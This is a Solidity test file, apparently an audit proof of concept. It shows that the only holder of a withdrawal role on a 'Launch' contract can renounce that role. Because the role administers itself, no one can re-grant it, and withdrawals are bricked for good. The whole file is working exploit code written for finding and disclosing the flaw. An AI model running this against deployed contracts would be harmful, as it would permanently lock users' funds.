// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_530_L00_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // The withdrawal address is set at initialize (normal owner configuration).
        // Suppose that address is attacker-controlled / compromised.
        address withdrawalAddr = testWithdrawalAddress;
        _attacker(withdrawalAddr);

        // Probe before: withdrawal role holder can update the withdrawal address
        vm.prank(withdrawalAddr);
        bool okBefore = _probe(
            "setWithdrawalAddress",
            address(launch),
            abi.encodeWithSelector(Launch.setWithdrawalAddress.selector, address(0x5555))
        );
        assertTrue(okBefore, "before probe failed");

        // Attack: the last (and only) WITHDRAWAL_ROLE member renounces itself.
        // renounceRole needs no admin approval; role admin of WITHDRAWAL_ROLE is
        // WITHDRAWAL_ROLE itself, so nobody (not even admin) can re-grant it.
        vm.prank(withdrawalAddr);
        launch.renounceRole(Launch.WITHDRAWAL_ROLE, withdrawalAddr);

        assertFalse(launch.hasRole(Launch.WITHDRAWAL_ROLE, withdrawalAddr), "role still held");

        // Probe after: a fresh call of the same kind must now revert
        vm.prank(withdrawalAddr);
        bool okAfter = _probe(
            "setWithdrawalAddress",
            address(launch),
            abi.encodeWithSelector(Launch.setWithdrawalAddress.selector, address(0x6666))
        );
        assertFalse(okAfter, "after probe succeeded");

        // Withdrawals are permanently bricked: no address holds WITHDRAWAL_ROLE
        vm.prank(withdrawalAddr);
        (bool wOk,) = address(launch).call(
            abi.encodeWithSelector(Launch.withdraw.selector, address(currency), 1)
        );
        assertFalse(wOk, "withdraw unexpectedly allowed");
    }
}
